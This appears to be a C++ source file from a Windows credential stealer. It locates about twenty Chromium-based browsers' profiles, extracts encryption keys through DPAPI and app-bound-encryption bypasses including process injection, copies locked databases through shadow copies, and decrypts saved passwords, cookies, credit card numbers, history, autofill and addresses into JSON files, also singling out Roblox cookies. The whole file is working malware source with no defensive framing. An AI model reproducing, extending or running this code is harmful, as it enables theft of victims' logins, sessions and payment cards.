#include "collector.hpp"

// ---------- browser roots / keys / blob decrypt ----------

std::vector<BrowserRootSpec> chromium_specs() {
    auto L = LOCAL.string(), R = ROAM.string();
    return {
        {"Chrome", {L + "/Google/Chrome/User Data"}},
        {"Edge", {L + "/Microsoft/Edge/User Data"}},
        {"EdgeTemp", {L + "/Temp/abe_*", L + "/Temp/edgeabe_*"}},
        {"ChromeBeta", {L + "/Google/Chrome Beta/User Data"}},
        {"ChromeSxS", {L + "/Google/Chrome SxS/User Data"}},
        {"Chromium", {L + "/Chromium/User Data"}},
        {"Brave", {L + "/BraveSoftware/Brave-Browser/User Data"}},
        {"Opera", {R + "/Opera Software/Opera Stable"}},
        {"OperaBeta", {R + "/Opera Software/Opera Stable Beta"}},
        {"OperaGX", {R + "/Opera Software/Opera GX Stable"}},
        {"Vought", {R + "/Browser from Vought"}},
        {"Vivaldi", {L + "/Vivaldi/User Data"}},
        {"CocCoc", {L + "/CocCoc/Browser/User Data"}},
        {"Yandex", {L + "/Yandex/YandexBrowser/User Data"}},
        {"360x", {L + "/360ChromeX/Chrome/User Data"}},
        {"360", {L + "/360chrome/Chrome/User Data"}},
        {"QQ", {L + "/Tencent/QQBrowser/User Data"}},
        {"DC", {L + "/DCBrowser/User Data"}},
        {"Sogou", {L + "/Sogou/SogouExplorer/User Data"}},
        {"Arc", {L + "/Packages/TheBrowserCompany.Arc_*/LocalCache/Local/Arc/User Data"}},
        {"DuckDuckGo", {L + "/Packages/DuckDuckGo.DesktopBrowser_*/LocalState/EBWebView"}},
    };
}

std::vector<fs::path> browser_roots(const std::vector<std::string>& patterns) {
    std::vector<fs::path> out;
    for (const auto& pattern : patterns) {
        std::vector<fs::path> candidates;
        if (has_wildcard(pattern)) candidates = glob_paths(pattern);
        else candidates.push_back(fs::path(pattern));
        for (const auto& c : candidates) {
            std::error_code ec;
            if (fs::is_directory(c, ec) && std::find(out.begin(), out.end(), c) == out.end()) out.push_back(c);
        }
    }
    return out;
}

static bool db_has_rows(const fs::path& db, const char* table) {
    std::error_code ec;
    if (!fs::is_regular_file(db, ec)) return false;
    std::vector<std::vector<std::string>> rows;
    if (!db_query(db, std::string("SELECT COUNT(*) FROM ") + table, rows) || rows.empty() || rows[0].empty()) return false;
    return rows[0][0] != "0";
}

std::vector<fs::path> browser_roots_for_spec(const BrowserRootSpec& spec) {
    struct CachedRoots {
        std::vector<fs::path> roots;
        size_t total = 0;
    };
    static std::unordered_map<std::string, CachedRoots> cache;

    std::string key = spec.name;
    for (const auto& pattern : spec.patterns) {
        key.push_back('\x1f');
        key += pattern;
    }
    auto found = cache.find(key);
    if (found == cache.end()) {
        std::vector<fs::path> roots = browser_roots(spec.patterns);
        CachedRoots cached;
        cached.total = roots.size();
        if (spec.name == "EdgeTemp") {
            std::vector<fs::path> useful;
            for (const auto& root : roots) {
                std::error_code ec;
                if (!fs::exists(root / "Local State", ec)) continue;
                bool has_data = false;
                for (const auto& prof : profiles(root)) {
                    if (db_has_rows(prof / "Login Data", "logins") ||
                        db_has_rows(prof / "Login Data For Account", "logins") ||
                        db_has_rows(prof / "Cookies", "cookies") ||
                        db_has_rows(prof / "Network/Cookies", "cookies") ||
                        db_has_rows(prof / "Web Data", "credit_cards")) {
                        has_data = true;
                        break;
                    }
                }
                if (has_data) useful.push_back(root);
            }
            cached.roots = std::move(useful);
        } else {
            cached.roots = std::move(roots);
        }
        found = cache.emplace(std::move(key), std::move(cached)).first;
    }
    if (spec.name == "EdgeTemp") {
        const auto& cached = found->second;
        logmsg("EdgeTemp roots: " + std::to_string(cached.roots.size()) + "/" + std::to_string(cached.total));
    }
    return found->second.roots;
}

bool same_key(const Bytes& a, const Bytes& b) { return a == b; }

void add_key(std::vector<Bytes>& keys, const Bytes& key) {
    if (key.empty()) return;
    for (const auto& k : keys) if (same_key(k, key)) return;
    keys.push_back(key);
}

std::vector<Bytes> chrome_keys(const fs::path& local_state, const std::string& browser, const fs::path& work) {
    std::string cache_key = local_state.string() + "|" + browser;
    for (const auto& [key, value] : KEY_CACHE) if (key == cache_key) return value;
    std::vector<Bytes> keys;
    try {
        J obj = parse_json_file(local_state);
        const J* oc = obj.get("os_crypt");
        std::string enc = jstr(oc, "encrypted_key");
        if (!enc.empty()) {
            Bytes raw = b64decode(enc);
            if (raw.size() >= 5 && std::memcmp(raw.data(), "DPAPI", 5) == 0) {
                Bytes key = dpapi_unprotect(Bytes(raw.begin() + 5, raw.end()));
                if (key.size() == 32) { add_key(keys, key); logmsg("key/" + browser + ": DPAPI v10 ok"); }
            }
        }
        std::string app = jstr(oc, "app_bound_encrypted_key");
        if (!app.empty()) {
            Bytes key = abe_key_offline(app, browser);
            if (key.size() == 32) {
                add_key(keys, key);
                logmsg("key/" + browser + ": offline ABE ok");
            } else {
                Bytes injected = abe_key_inject_best(app, browser, work);
                if (injected.size() == 32) { add_key(keys, injected); logmsg("key/" + browser + ": inject ABE ok"); }
                else {
                    Bytes com = abe_key_com(app, browser);
                    if (com.size() == 32) { add_key(keys, com); logmsg("key/" + browser + ": com ABE ok"); }
                }
            }
        }
    } catch (const std::exception& e) { failmsg(std::string("key/") + browser + ": " + e.what()); }
    KEY_CACHE.emplace_back(cache_key, keys);
    return keys;
}

Bytes strip_cookie_prefix(const Bytes& plaintext, const Bytes& tag) {
    if (tag == Bytes{'v', '2', '0'} && plaintext.size() >= 32) return Bytes(plaintext.begin() + 32, plaintext.end());
    if (tag == Bytes{'v', '1', '0'} && plaintext.size() >= 32) {
        int printable = 0;
        for (size_t i = 0; i < 32; ++i) if (plaintext[i] >= 32 && plaintext[i] < 127) ++printable;
        if (printable < 24) return Bytes(plaintext.begin() + 32, plaintext.end());
    }
    return plaintext;
}

std::string decrypt_blob(const Bytes& blob, const std::vector<Bytes>& keys, bool cookie) {
    if (blob.empty()) return "";
    try {
        if (blob.size() >= 3 && (std::memcmp(blob.data(), "v10", 3) == 0 || std::memcmp(blob.data(), "v20", 3) == 0)) {
            Bytes nonce(blob.begin() + 3, blob.begin() + 15);
            Bytes ct_tag(blob.begin() + 15, blob.end());
            Bytes tag(blob.begin(), blob.begin() + 3);
            for (const auto& key : keys) {
                Bytes plain = aes_gcm_decrypt(key, nonce, ct_tag, {});
                if (!plain.empty()) {
                    if (cookie) plain = strip_cookie_prefix(plain, tag);
                    return readable(plain);
                }
            }
            return "";
        }
        if (blob.size() >= 4 && blob[0] == 1 && blob[1] == 0 && blob[2] == 0 && blob[3] == 0)
            return readable(dpapi_unprotect(blob));
    } catch (...) { return ""; }
    return "";
}

std::string format_time(const std::string& value) {
    try {
        if (value.empty()) return "-";
        unsigned long long v = std::stoull(value);
        if (!v) return "-";
        std::time_t t = 0;
        if (v > 10000000000000ULL) t = (std::time_t)((v / 1000000ULL) - 11644473600ULL);
        else t = (std::time_t)v;
        std::tm tm{};
        gmtime_s(&tm, &t);
        char buf[64]{};
        std::strftime(buf, sizeof(buf), "%Y-%m-%d %H:%M:%S", &tm);
        return buf;
    } catch (...) { return value.empty() ? "-" : value; }
}

static bool copy_one_file(const fs::path& src, const fs::path& dst) {
    std::error_code ec;
    if (!fs::exists(src, ec)) return false;
    HANDLE h = CreateFileW(src.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING,
                           FILE_FLAG_SEQUENTIAL_SCAN | FILE_FLAG_BACKUP_SEMANTICS, nullptr);
    fs::create_directories(dst.parent_path(), ec);
    if (h == INVALID_HANDLE_VALUE) {
        fs::copy_file(src, dst, fs::copy_options::overwrite_existing, ec);
        return !ec;
    }
    std::ofstream f(dst, std::ios::binary);
    std::vector<char> buf(1 << 20);
    DWORD read = 0;
    bool good = true;
    BOOL ok = TRUE;
    while ((ok = ReadFile(h, buf.data(), (DWORD)buf.size(), &read, nullptr)) && read) {
        f.write(buf.data(), read);
        good = good && f.good();
    }
    f.close();
    CloseHandle(h);
    return good && ok;
}

bool copy_live(const fs::path& src, const fs::path& dst) {
    std::optional<fs::path> snap = vss_map_path(src);
    if (snap && copy_one_file(*snap, dst)) {
        logmsg("vss/copy: " + src.filename().string());
        copy_one_file(fs::path(snap->string() + "-wal"), fs::path(dst.string() + "-wal"));
        copy_one_file(fs::path(snap->string() + "-journal"), fs::path(dst.string() + "-journal"));
        return true;
    }
    if (!copy_one_file(src, dst)) {
        std::string display = src.string();
        std::replace(display.begin(), display.end(), '/', '\\');
        logmsg("copy failed: " + display);
        return false;
    }
    copy_one_file(fs::path(src.string() + "-wal"), fs::path(dst.string() + "-wal"));
    copy_one_file(fs::path(src.string() + "-journal"), fs::path(dst.string() + "-journal"));
    return true;
}

Bytes aesgcm_decrypt_parts(const Bytes& key, const Bytes& blob, const Bytes& aad) {
    if (blob.size() < 16 || key.size() != 32) return {};
    return aes_gcm_decrypt(key, Bytes(blob.begin(), blob.begin() + 12), Bytes(blob.begin() + 12, blob.end()), aad);
}

static bool db_query_uri(const std::string& uri, const std::string& sql, std::vector<std::vector<std::string>>& rows) {
    rows.clear();
    sqlite3* con = nullptr;
    if (sqlite3_open_v2(uri.c_str(), &con, SQLITE_OPEN_READONLY | SQLITE_OPEN_URI, nullptr) != SQLITE_OK) {
        sqlite3_close(con);
        return false;
    }
    sqlite3_stmt* st = nullptr;
    if (sqlite3_prepare_v2(con, sql.c_str(), -1, &st, nullptr) != SQLITE_OK) {
        if (st) sqlite3_finalize(st);
        sqlite3_close(con);
        return false;
    }
    bool ok = true;
    int rc = SQLITE_DONE;
    while ((rc = sqlite3_step(st)) == SQLITE_ROW) {
        std::vector<std::string> row;
        for (int i = 0; i < sqlite3_column_count(st); ++i) {
            const void* blob = sqlite3_column_blob(st, i);
            int n = sqlite3_column_bytes(st, i);
            if (blob && n > 0) row.emplace_back((const char*)blob, n);
            else row.push_back("");
        }
        rows.push_back(row);
    }
    if (rc != SQLITE_DONE) ok = false;
    sqlite3_finalize(st);
    sqlite3_close(con);
    if (!ok) rows.clear();
    return ok;
}

bool db_query(const fs::path& db, const std::string& sql, std::vector<std::vector<std::string>>& rows) {
    std::string path = db.string();
    std::replace(path.begin(), path.end(), '\\', '/');
    std::string uri = "file:///";
    static const char* hex = "0123456789ABCDEF";
    for (unsigned char c : path) {
        if (std::isalnum(c) || c == '/' || c == ':' || c == '_' || c == '.' || c == '-' || c == '~') uri.push_back((char)c);
        else { uri += '%'; uri += hex[c >> 4]; uri += hex[c & 15]; }
    }
    if (db_query_uri(uri + "?mode=ro", sql, rows)) return true;
    return db_query_uri(uri + "?immutable=1", sql, rows);
}

Bytes yandex_data_key(const fs::path& db, const std::vector<Bytes>& keys) {
    try {
        std::vector<std::vector<std::string>> rows;
        if (db_query(db, "SELECT sealed_key FROM active_keys", rows) && !rows.empty() && !rows[0][0].empty()) return {};
        rows.clear();
        if (!db_query(db, "SELECT value FROM meta WHERE key = 'local_encryptor_data'", rows) || rows.empty() || rows[0][0].empty()) return {};
        Bytes blob(rows[0][0].begin(), rows[0][0].end());
        size_t marker = 0;
        for (size_t i = 0; i + 3 <= blob.size(); ++i) if (std::memcmp(blob.data() + i, "v10", 3) == 0) { marker = i + 3; break; }
        if (!marker || marker > blob.size()) return {};
        size_t len = std::min<size_t>(96, blob.size() - marker);
        Bytes payload(blob.begin() + marker, blob.begin() + marker + len);
        for (const auto& master : keys) {
            Bytes inner = aesgcm_decrypt_parts(master, payload, {});
            if (inner.size() >= 36 && std::memcmp(inner.data(), "\x08\x01\x12\x20", 4) == 0)
                return Bytes(inner.begin() + 4, inner.begin() + 36);
        }
    } catch (const std::exception& e) { failmsg(std::string("yandex key: ") + e.what()); }
    return {};
}

Bytes yandex_login_aad(const std::string& origin, const std::string& ue, const std::string& uv,
                              const std::string& pe, const std::string& realm) {
    std::vector<std::string> fields = {origin, ue, uv, pe, realm};
    Bytes out;
    for (size_t i = 0; i < fields.size(); ++i) {
        if (i) out.push_back(0);
        out.insert(out.end(), fields[i].begin(), fields[i].end());
    }
    return out;
}

std::vector<fs::path> profiles(const fs::path& user_data) {
    static std::unordered_map<fs::path, std::vector<fs::path>> cache;
    auto found_it = cache.find(user_data);
    if (found_it == cache.end()) {
        std::vector<fs::path> found;
        std::error_code ec;
        if (fs::is_directory(user_data, ec)) {
            for (const auto& e : fs::directory_iterator(user_data, ec)) {
                if (!e.is_directory()) continue;
                std::string n = e.path().filename().string();
                if (n == "Default" || n.rfind("Profile ", 0) == 0 || n == "Guest Profile") found.push_back(e.path());
            }
            bool flat = false;
            for (const char* rel : {"Cookies", "Network/Cookies", "Login Data", "Login Data For Account", "Web Data"})
                if (fs::exists(user_data / rel, ec)) flat = true;
            if (flat && std::find(found.begin(), found.end(), user_data) == found.end()) found.push_back(user_data);
        }
        found_it = cache.emplace(user_data, std::move(found)).first;
    }
    const std::vector<fs::path>& found = found_it->second;
    std::string names = "[";
    for (size_t i = 0; i < found.size(); ++i) {
        if (i) names += ", ";
        names += "'" + found[i].filename().string() + "'";
    }
    names += "]";
    logmsg("profiles/" + user_data.filename().string() + ": " + names);
    return found;
}


void collect_chromium(const fs::path& stage, const fs::path& abe_out, const fs::path& work) {
    auto engine_labels = import_abe_outputs(stage, abe_out);
    for (const auto& spec : CHROMIUM_SPECS) {
        auto roots = browser_roots_for_spec(spec);
        if (roots.empty()) { logmsg("browser/" + spec.name + ": root missing"); continue; }
        for (size_t index = 0; index < roots.size(); ++index) {
            std::string browser_label = roots.size() == 1 ? spec.name : spec.name + std::to_string(index + 1);
            auto keys = chrome_keys(roots[index] / "Local State", spec.name, work);
            logmsg("browser/" + browser_label + ": key count " + std::to_string(keys.size()));
            for (const auto& prof : profiles(roots[index])) {
                std::string label = browser_label + "_" + prof.filename().string();
                if (engine_labels.count(label)) {
                    logmsg("browser/" + label + ": using ABE engine output");
                    fs::path engine_dir = stage / "browser" / label;
                    std::vector<std::vector<std::string>> engine_cookies =
                        read_table_rows(engine_dir / "cookies.json", {"host", "name", "path", "expires", "value"});
                    write_json_table(engine_dir / "cookies.json", {"host", "name", "path", "expires", "value"}, engine_cookies);
                    add_roblox_cookies(label, engine_cookies);
                    counts_for(label).cookies = std::max(counts_for(label).cookies, (int)engine_cookies.size());
                    continue;
                }
                fs::path wdir = stage / "browser" / label;
                std::error_code ec;
                std::vector<std::vector<std::string>> cookie_rows, password_rows, card_rows, history_rows, autofill_rows;
                struct Source { std::string kind, rel, table, cols, order; };
                std::vector<Source> sources;
                if (spec.name == "Yandex") {
                    sources.push_back({"cookies", "Cookies", "cookies", "host_key,name,path,expires_utc,encrypted_value", ""});
                    sources.push_back({"cookies", "Network/Cookies", "cookies", "host_key,name,path,expires_utc,encrypted_value", ""});
                    sources.push_back({"passwords", "Login Data", "logins", "origin_url,username_element,username_value,password_element,password_value,signon_realm", ""});
                    sources.push_back({"cards", "Web Data", "records", "guid,public_data,private_data", ""});
                } else {
                    sources.push_back({"cookies", "Cookies", "cookies", "host_key,name,path,expires_utc,encrypted_value", ""});
                    sources.push_back({"cookies", "Network/Cookies", "cookies", "host_key,name,path,expires_utc,encrypted_value", ""});
                    sources.push_back({"passwords", "Login Data", "logins", "origin_url,username_value,password_value", ""});
                    sources.push_back({"passwords", "Login Data For Account", "logins", "origin_url,username_value,password_value", ""});
                    sources.push_back({"cards", "Web Data", "credit_cards", "name_on_card,card_number_encrypted,expiration_month,expiration_year", ""});
                }
                // history + autofill land identically on every engine
                sources.push_back({"history", "History", "urls", "url,title,visit_count,last_visit_time", "ORDER BY visit_count DESC LIMIT 2000"});
                sources.push_back({"autofill", "Web Data", "autofill", "name,value,date_created,count", "ORDER BY date_created DESC LIMIT 1000"});
                for (const auto& source : sources) {
                    fs::path src = prof / source.rel;
                    if (!fs::exists(src, ec)) continue;
                    fs::path tmp = wdir / (src.filename().string() + source.kind + ".copy");
                    if (!copy_live(src, tmp)) { logmsg("copy skipped/" + label + "/" + source.rel); continue; }
                    std::vector<std::vector<std::string>> db_rows;
                    std::string sql = "SELECT " + source.cols + " FROM " + source.table;
                    if (!source.order.empty()) sql += " " + source.order;
                    if (!db_query(tmp, sql, db_rows)) { failmsg("db/" + label + "/" + source.rel + ": query failed"); continue; }
                    logmsg("db/" + label + "/" + source.rel + ": " + std::to_string(db_rows.size()) + " rows");
                    if (source.kind == "cookies") {
                        for (const auto& r : db_rows) {
                            if (r.size() < 5) continue;
                            Bytes v(r[4].begin(), r[4].end());
                            cookie_rows.push_back({r[0], r[1], r[2], format_time(r[3]), decrypt_blob(v, keys, true)});
                        }
                    } else if (spec.name == "Yandex" && source.kind == "passwords") {
                        Bytes data_key = yandex_data_key(tmp, keys);
                        for (const auto& r : db_rows) {
                            if (r.size() < 6) continue;
                            Bytes aad = yandex_login_aad(r[0], r[1], r[2], r[3], r[5]);
                            Bytes value(r[4].begin(), r[4].end());
                            password_rows.push_back({r[0], r[2], readable(aesgcm_decrypt_parts(data_key, value, aad))});
                        }
                    } else if (spec.name == "Yandex" && source.kind == "cards") {
                        Bytes data_key = yandex_data_key(tmp, keys);
                        for (const auto& r : db_rows) {
                            if (r.size() < 3) continue;
                            J pub = parse_json_text(r[1]);
                            Bytes private_blob(r[2].begin(), r[2].end());
                            Bytes plain = aesgcm_decrypt_parts(data_key, private_blob, Bytes(r[0].begin(), r[0].end()));
                            J priv = parse_json_text(std::string(plain.begin(), plain.end()));
                            std::string holder = jstr(&pub, "card_holder");
                            if (holder.empty()) holder = jstr(&pub, "card_title");
                            card_rows.push_back({holder, jstr(&priv, "full_card_number"),
                                                 jstr(&pub, "expire_date_month"), jstr(&pub, "expire_date_year")});
                        }
                    } else if (source.kind == "history") {
                        for (const auto& r : db_rows)
                            if (r.size() >= 4) history_rows.push_back({r[0], r[1], r[2], format_time(r[3])});
                    } else if (source.kind == "autofill") {
                        for (const auto& r : db_rows)
                            if (r.size() >= 4) autofill_rows.push_back({r[0], r[1], r[2], format_time(r[3])});
                    } else if (source.kind == "passwords") {
                        for (const auto& r : db_rows) {
                            if (r.size() < 3) continue;
                            Bytes v(r[2].begin(), r[2].end());
                            password_rows.push_back({r[0], r[1], decrypt_blob(v, keys)});
                        }
                    } else {
                        for (const auto& r : db_rows) {
                            if (r.size() < 4) continue;
                            Bytes v(r[1].begin(), r[1].end());
                            card_rows.push_back({r[0], decrypt_blob(v, keys), r[2], r[3]});
                        }
                    }
                }
                for (fs::directory_iterator it(wdir, ec), end; it != end && !ec; it.increment(ec))
                    if (it->path().filename().string().find("copy") != std::string::npos) fs::remove(it->path(), ec);
                // addresses: schema drifts across chromium versions — PRAGMA the
                // columns, then emit dynamic-header rows; autofill_profiles or
                // local_addresses, whichever this build ships
                fs::path web_data = prof / "Web Data";
                std::vector<std::string> addr_headers;
                std::vector<std::vector<std::string>> addr_rows;
                if (fs::exists(web_data, ec)) {
                    fs::path atmp = wdir / "WebDataAddr.copy";
                    if (copy_live(web_data, atmp)) {
                        for (const char* table : {"autofill_profiles", "local_addresses"}) {
                            std::vector<std::vector<std::string>> info, pragma_rows;
                            if (!db_query(atmp, "SELECT * FROM " + std::string(table) + " LIMIT 100", info) || info.empty()) continue;
                            if (!db_query(atmp, "PRAGMA table_info(" + std::string(table) + ")", pragma_rows)) continue;
                            for (const auto& p : pragma_rows)
                                if (!p.empty()) addr_headers.push_back(p[1]);
                            if (addr_headers.empty()) { addr_headers.clear(); continue; }
                            for (const auto& r : info) {
                                std::vector<std::string> row(addr_headers.size(), "-");
                                for (size_t i = 0; i < r.size() && i < addr_headers.size(); ++i) row[i] = r[i];
                                addr_rows.push_back(row);
                            }
                            break;
                        }
                        fs::remove(atmp, ec);
                    }
                }
                write_json_table(wdir / "cookies.json", {"host", "name", "path", "expires", "value"}, cookie_rows);
                add_roblox_cookies(label, cookie_rows);
                write_json_table(wdir / "passwords.json", {"origin", "username", "password"}, password_rows);
                write_json_table(wdir / "cards.json", {"name", "number", "month", "year"}, card_rows);
                write_json_table(wdir / "history.json", {"url", "title", "visits", "last_visit"}, history_rows);
                write_json_table(wdir / "autofill.json", {"field", "value", "count", "created"}, autofill_rows);
                if (!addr_headers.empty()) write_json_table(wdir / "addresses.json", addr_headers, addr_rows);
                Counts& c = counts_for(label);
                c.cookies += (int)cookie_rows.size();
                c.passwords += (int)password_rows.size();
                c.cards += (int)card_rows.size();
                c.history += (int)history_rows.size();
                c.autofill += (int)autofill_rows.size() + (int)addr_rows.size();
            }
        }
    }
}
